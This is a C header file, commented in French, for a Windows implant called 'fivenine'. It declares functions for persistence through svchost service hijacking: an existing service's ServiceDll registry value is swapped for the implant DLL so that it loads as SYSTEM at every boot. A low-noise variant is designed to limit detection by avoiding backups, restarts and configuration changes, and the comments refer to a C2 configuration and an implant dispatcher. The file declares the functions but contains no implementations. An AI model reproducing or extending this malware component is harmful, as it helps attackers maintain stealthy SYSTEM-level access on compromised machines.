#ifndef FIVENINE_H
#define FIVENINE_H

#ifdef __cplusplus
extern "C" {
#endif

int fivenine_install(void);
int fivenine_uninstall(void);
int fivenine_is_installed(void);

/* Persistance par détournement d'un service Windows EXISTANT (svchost).
 * Le ServiceDll du service choisi est remplacé par notre DLL : au prochain
 * démarrage (et à chaque boot), svchost.exe charge l'implant dans un
 * processus légitime, en SYSTEM. Retour 0 = succès, < 0 = code d'erreur. */
int fivenine_svc_install(const char *dll_path, char *info_out, size_t info_len);

/* Restaure le service détourné (ServiceDll + type de démarrage + actions
 * de reprise d'échec) et supprime la sauvegarde. */
int fivenine_svc_uninstall(char *info_out, size_t info_len);

/* ==========================================================
 * PERSISTANCE SERVICE MINIMALE (SVC_PERSIST_MIN)
 * ==========================================================
 * Variante à faible bruit, SANS remplacer SVC_PERSIST.
 *
 *  - exige admin/SYSTEM déjà présent : PAS runas, PAS svc_status.txt ;
 *  - PAS svchost.exe copié, PAS schtasks, PAS PERSIST ;
 *  - service svchost DÉJÀ présent, ARRÊTÉ, NON désactivé, hors blocklist,
 *    DÉJÀ SERVICE_AUTO_START, avec Parameters\ServiceDll ;
 *  - UNE seule écriture registre : ServiceDll -> dll_path (signée si possible) ;
 *  - PAS ChangeServiceConfig(AUTO_START), PAS ChangeServiceConfig2,
 *    PAS RESTART/5000, PAS StartServiceA, PAS backup registre, PAS config C2 ;
 *  - conserve l'original (nom + ServiceDll + type) EN MÉMOIRE pour
 *    SVC_UNPERSIST_MIN dans la même session ;
 *  - PAS de promesse « non détecté » : Defender/EDR peuvent voir la modif.
 *
 * fivenine_min_svc_install : retourne 0 ou code <0 (FSVC_MIN_ERR_*).
 * fivenine_min_svc_uninstall : restaure ServiceDll + type d'origine si
 * disponible en mémoire ; sinon snapshot/restauration manuelle. */
int fivenine_min_svc_install(const char *dll_path, char *info_out, size_t info_len);
int fivenine_min_svc_uninstall(char *info_out, size_t info_len);

#define FSVC_MIN_ERR_NOT_ADMIN   (-100)
#define FSVC_MIN_ERR_NO_SCM      (-101)
#define FSVC_MIN_ERR_NO_CANDIDAT (-2)
#define FSVC_MIN_ERR_MODIFY      (-4)
#define FSVC_MIN_ERR_NO_STATE    (-6)

/* Codes de retour partagés avec le dispatch implant */
#define FSVC_ERR_NOT_ADMIN   (-100)
#define FSVC_ERR_NO_SCM      (-101)
#define FSVC_ERR_NO_CANDIDAT (-2)
#define FSVC_ERR_BACKUP      (-3)
#define FSVC_ERR_MODIFY      (-4)
#define FSVC_ERR_START       (-5)

#ifdef __cplusplus
}
#endif

#endif